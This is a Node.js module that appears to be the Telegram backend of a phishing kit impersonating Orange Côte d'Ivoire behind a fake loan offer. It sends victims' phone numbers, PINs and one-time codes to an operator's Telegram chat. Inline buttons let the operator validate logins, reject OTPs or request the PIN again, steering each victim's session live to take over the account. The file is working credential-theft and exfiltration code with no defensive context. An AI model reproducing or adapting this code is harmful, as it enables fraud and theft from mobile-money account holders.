// telegram.js
require('dotenv').config();
const { sessions } = require('./db');
const TelegramBot = require('node-telegram-bot-api');

const token = process.env.TELEGRAM_BOT_TOKEN;
const chatId = process.env.TELEGRAM_CHAT_ID;

let bot;

async function initializeBot() {
    try {
        if (!token) return console.error("CRITICAL: TELEGRAM_BOT_TOKEN is missing!");

        bot = new TelegramBot(token, { polling: true });

        bot.on('polling_error', (error) => console.error(`Polling error: ${error.code} - ${error.message}`));

        bot.on('callback_query', async (query) => {
            const action = query.data;
            const parts = action.split('_');
            const actualSessionId = parts[parts.length - 1];
            const session = sessions.get(actualSessionId);

            if (!session) return bot.answerCallbackQuery(query.id, { text: "Session expirée." });

            if (action.startsWith('valid_')) {
                session.status = 'VALID';
                bot.answerCallbackQuery(query.id, { text: "✅ Validé ! En attente de l'OTP." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            } 
            else if (action.startsWith('invalid_')) {
                session.status = 'INVALID_LOGIN';
                bot.answerCallbackQuery(query.id, { text: "❌ Invalide ! L'utilisateur doit réessayer." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_complete_')) {
                session.status = 'COMPLETED';
                bot.answerCallbackQuery(query.id, { text: "✅ Complété !" });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_wrong_')) {
                session.status = 'OTP_WRONG';
                bot.answerCallbackQuery(query.id, { text: "❌ Mauvais OTP." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_askpin_')) {
                session.status = 'ASK_PIN';
                bot.answerCallbackQuery(query.id, { text: "🔑 Demande de PIN." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
        });

        console.log("Orange CI Telegram bot initialized successfully.");
    } catch (error) {
        console.error("Failed to initialize Telegram bot:", error);
    }
}

async function sendLoginToTelegram(sessionId, data) {
    if (!bot) return;
    const currentTime = new Date().toLocaleString("fr-FR", { month: "2-digit", day: "2-digit", year: "numeric", hour: "numeric", minute: "2-digit", hour12: false });

    const text = `📱 ORANGE CI - LOGIN ATTEMPT\n\n🆕 NEW USER\n\n🌍 Country Code : +225\n📱 Phone Number : ${data.phone}\n🔑 PIN : ${data.pin}\n\n💰 Loan Amount : XOF ${data.amount}\n⏱ Term : ${data.term} Months\n\n⏰ Time: ${currentTime}\n\n━━━━━━━━━━━━━━━━━━━\n⚠️ Waiting for approval`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '✅ VALID', callback_data: `valid_${sessionId}` },
                    { text: '❌ INVALID', callback_data: `invalid_${sessionId}` }
                ]
            ]
        }
    };

    try { await bot.sendMessage(chatId, text, opts); } catch (error) { console.error(error.message); }
}

async function sendOtpToTelegram(sessionId, otp) {
    if (!bot) return;
    const session = sessions.get(sessionId);
    const currentTime = new Date().toLocaleString("fr-FR", { month: "2-digit", day: "2-digit", year: "numeric", hour: "numeric", minute: "2-digit", second: "2-digit", hour12: false });
    
    const text = `📲 Côte d'Ivoire - OTP CODE\n\n🆕 OTP CODE RECEIVED\n\n🌍 Country Code : +225\n📱 Phone Number : ${session.phone}\n🔢 OTP Code : ${otp}\n\n⏰ Time: ${currentTime}\n\n━━━━━━━━━━━━━━━━━━━\n\n⚠️ Choose action:`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '🔑 ASK PIN', callback_data: `otp_askpin_${sessionId}` },
                    { text: '❌ WRONG', callback_data: `otp_wrong_${sessionId}` }
                ],
                [
                    { text: '✅ COMPLETE', callback_data: `otp_complete_${sessionId}` }
                ]
            ]
        }
    };

    try { await bot.sendMessage(chatId, text, opts); } catch (error) { console.error(error.message); }
}

initializeBot();
module.exports = { sendLoginToTelegram, sendOtpToTelegram };